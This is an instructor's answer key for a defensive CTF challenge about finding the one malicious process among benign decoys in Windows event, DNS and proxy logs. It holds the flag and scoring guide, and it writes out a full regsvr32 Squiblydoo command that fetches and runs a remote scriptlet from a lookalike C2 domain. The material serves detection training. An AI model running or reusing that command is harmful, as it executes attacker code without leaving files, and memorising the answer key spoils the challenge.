# Writeup — Challenge 4 · "10C_M4Z3"

**Module 8 · Final CTF · Instructor copy — contains the flag.**

| | |
|---|---|
| Artefacts | `samples/Module8/C4_IOC_Maze/artefacts/` (`sysmon_events.xml`, `dns_client.log`, `http_proxy.log`) |
| Host | `wvvm` `10.10.10.4` |
| Scenario date | 2026-03-21, 14:02:11Z – 14:03:13Z |
| Method | Artefact analysis only. **Nothing executed, nothing resolved.** |
| Flag | `CTF{m4z3_regsvr32.exe_t1218_010_8220_n0_f1l3}` |
| Generator | `private/Module8/Tools/mkiocs.py` |
| Facts | `samples/Module8/C4_IOC_Maze/_facts.json` |

---

## 0. What this challenge is testing

**Negative analysis.** Six suspicious-looking activities; one malicious. The
five decoys are each *louder* than the real attack:

- a `powershell Invoke-WebRequest` to a bare IP
- a `rundll32` DLL invocation
- a `schtasks` task creation
- a write into `AppData\Roaming`
- a random-label CDN domain

Every one of those is a pattern a keyword rule fires on. **None is malicious.**
The real chain uses none of them.

---

## 1. Answer key

| # | Question | Answer | Pts |
|---|---|---|---|
| 1 | Malicious LOLBin + technique | **`regsvr32.exe`**, **T1218.010** (Squiblydoo) | 15 |
| 2 | Malicious PID | **`8220`** | 10 |
| 3 | C2 domain + IP | **`update.microsoft-sync.net`**, **`45.142.212.61`** | 15 |
| 4 | Three decoys + owning product | see §5 | 30 |
| 5 | Missing artefact + why | **EventID 11 (no file write)** | 20 |
| 6 | Flag | **`CTF{m4z3_regsvr32.exe_t1218_010_8220_n0_f1l3}`** | 20 |

**Total: 110.**

---

## 2. Task 1 — the malicious LOLBin

> **Question** (15 pts)
>
> Which process is malicious, and which LOLBAS technique does it use?

```bash
grep -o 'CommandLine">[^<]*' artefacts/sysmon_events.xml | grep -i 'http'
```

```
regsvr32.exe /s /n /u /i:http://update.microsoft-sync.net/v2/pl.txt scrobj.dll
```

**Answer: `regsvr32.exe`** — ATT&CK **T1218.010**, *Signed Binary Proxy Execution:
Regsvr32*, commonly called **Squiblydoo**.

Why the arguments are the tell:

| Arg | Meaning | Why it matters |
|---|---|---|
| `/s` | silent — no UI | keeps the user unaware |
| `/n` | don't call `DllRegisterServer` | not registering anything |
| `/u` | unregister | combined with `/n`, skips COM entirely |
| **`/i:http://…`** | **run a scriptlet from a URL** | executes remote code |
| `scrobj.dll` | the signed Microsoft COM scriptlet host | provides the trust |

`scrobj.dll` is legitimately used by `regsvr32 /i:` to run local scriptlets.
Pointing `/i:` at **HTTP** is the abuse: a signed Microsoft binary fetching and
executing attacker script, with **no file on disk**.

> **The parent is the clue, not the command.** `regsvr32` normally runs from an
> installer or `mmc.exe`. Here its parent is **`explorer.exe`**, user
> `LocalAdmin` — i.e. a person double-clicked something.

---

## 3. Task 2 — PID

> **Question** (10 pts)
>
> What is the malicious process's PID?

```bash
grep -A10 'regsvr32' artefacts/sysmon_events.xml | grep -o 'ProcessId">[0-9]*'
```

**`8220`**, appearing in three records:

```
EID  1 | PID=8220 | 14:03:12 | regsvr32.exe   <- process created
EID 22 | PID=8220 | 14:03:13 | update.microsoft-sync.net
EID  3 | PID=8220 | 14:03:13 | -> 45.142.212.61:80
```

Three events for one PID = one chain.

---

## 4. Task 3 — infrastructure

> **Question** (15 pts)
>
> What is the C2 domain and its resolved IP?

```bash
grep 'microsoft-sync' artefacts/dns_client.log artefacts/http_proxy.log
```

**Domain:** `update.microsoft-sync.net`
**IP:** `45.142.212.61`

```bash
grep 'update.microsoft-sync' artefacts/dns_client.log
#  6 ... 0 update.microsoft-sync.net   45.142.212.61
```

Two ways the domain fails the Microsoft test (the task asks for two):

1. **Suffix ownership.** Microsoft owns `microsoft.com` and `windowsupdate.com`.
   The registrable domain here is **`microsoft-sync.net`** — `.net`, and
   `microsoft-sync` is not a Microsoft-owned label. Microsoft does not use
   hyphenated lookalikes under `.net`.
2. **Shape of a real Microsoft update host.** Genuine endpoints live under
   `update.microsoft.com`, `windowsupdate.com`, or `*.delivery.mp.microsoft.com`
   — and they are reached over **HTTPS**, not plain HTTP to `/v2/pl.txt`.

The `45.142.212.61` address is not in any Microsoft range.

---

## 5. Task 4 — the five decoys, dismissed

> **Question** (30 pts)
>
> Name **three** of the five benign-but-suspicious activities, and the legitimate software each belongs to.

| # | Candidate | PID | Parent | Owning software | Verdict |
|---|---|---|---|---|---|
| D1 | `powershell.exe Invoke-WebRequest http://20.70.254.11/wu.cab` | 7100 | `svchost.exe` (SYSTEM) | Windows Update helper | **benign** |
| D2 | `rundll32.exe printui.dll,PrintUIEntry /il` | 7432 | `explorer.exe` | Windows printer UI | **benign** |
| D3 | `schtasks.exe /Create /TN GoogleUpdateTaskMachineUA` | 7604 | `GoogleUpdate.exe` | Google Update | **benign** |
| D4 | `slack.exe --update` writing `AppData\Roaming\Slack\` | 7712 | `C:\Program Files\Slack\slack.exe` | Slack | **benign** |
| D5 | `a1847.g.akamai.net` | — | — | Akamai CDN | **benign** |

**Why each is legitimate:**

- **D1** — the parent is `svchost.exe` running as **SYSTEM**, and a bare-IP
  `Invoke-WebRequest` for a `.cab` is a legitimate enterprise update pattern.
  A bare IP is suspicious in a *user* context; from a SYSTEM service it is
  routine.
- **D2** — `printui.dll,PrintUIEntry` is the documented Windows printer
  properties entry point. It has been invoked this way since Windows 2000.
  `rundll32` is a LOLBin **and** a 30-year-old OS mechanism; being signed and
  abused does not make every use malicious.
- **D3** — the parent is **`GoogleUpdate.exe`**, writing its own task
  `GoogleUpdateTaskMachineUA`. Real products schedule real tasks.
- **D4** — `AppData\Roaming` is where Slack, Discord, Teams and VS Code all keep
  state. A self-updater writing its own log there is expected.
- **D5** — `a1847.g.akamai.net` is a legitimately random-looking Akamai edge
  hostname. **Randomness alone is not an IOC.**

**Scoring note:** 10 pts per decoy, naming both the parent and the product. A
decoy listed but not attributed to software = 5 pts.

---

## 6. Task 5 — the absence: no EventID 11

> **Question** (20 pts)
>
> What single artefact is **absent** from the malicious chain — even though the loudest decoys have it, and the malicious process downloads its payload over the network — and why is its absence the strongest signal you have?

Process → events:

```
powershell.exe       ['1', '11']       <- writes Temp\wu.cab
rundll32.exe         ['1']
schtasks.exe         ['1']
slack.exe            ['1', '11']       <- writes Slack\logs\update.log
regsvr32.exe         ['1', '22', '3']  <- writes NOTHING
```

**Answer: EventID 11 (FileCreate) is missing from the malicious chain.**

The malicious process **downloads a payload over the network** (EventID 22
resolves the domain, EventID 3 connects to `45.142.212.61:80`) **and writes
nothing to disk**. The two loudest decoys — the PowerShell downloader and the
Slack updater — each do write a file.

**Why that is the strongest signal:**

File-based detection is structurally blind to fileless execution. A rule that
fires on "new executable written to `AppData`" cannot see this attack at all,
because no such file ever exists — the payload lives in `regsvr32`'s own memory,
fetched and run by `scrobj.dll`. The *absence* of a file event **combined with**
the presence of a network event is the highest-signal pattern in the dataset.

Catching this requires **process-lineage** + **network** correlation, not
filesystem monitoring.

> **Teaching point:** the technique in Task 1 was chosen *because* it leaves no
> file. That is not an accident of the scenario; it is why adversaries use it.

---

## 7. Task 6 — the flag

> **Question** (20 pts)
>
> What is the flag?

```
lolbin    = regsvr32.exe          (lowercase, extension KEPT)
technique = T1218.010 -> t1218_010
pid       = 8220
nofile    = n0_f1l3               (literal)

CTF{m4z3_regsvr32.exe_t1218_010_8220_n0_f1l3}
```

---

## 8. Marking guide

| Wrong answer | Diagnosis |
|---|---|
| T1 = `T1218` only | Used the parent technique instead of the sub-technique. Very common; the brief asks for the LOLBAS-specific ID. |
| T1 = `rundll32.exe` | Took the loudest decoy. Check whether they noticed the `explorer.exe` parent is *shared* with the real attack — that is the discriminator. |
| T2 = `7432` | The rundll32 PID — same parent, wrong process. |
| T4 flags 5+ as malicious | **Alert-fatigue failure.** Award T4 marks only for the decoys correctly cleared. |
| T5 = "EventID 3" | Confused a present event for a missing one. Re-read: the malicious PID has 1, 22, *and* 3. |
| T6 malformed | Usually the technique slot (`t1218` instead of `t1218_010`). |

---

## 9. Reproduce

```bash
cd private/Module8/Tools
python3 mkiocs.py --outdir ../../../samples/Module8/C4_IOC_Maze/artefacts
```

Deterministic. `_facts.json` holds ground truth: malicious PID `8220`, domain,
IP, and `"files_written_by_attack": 0`.
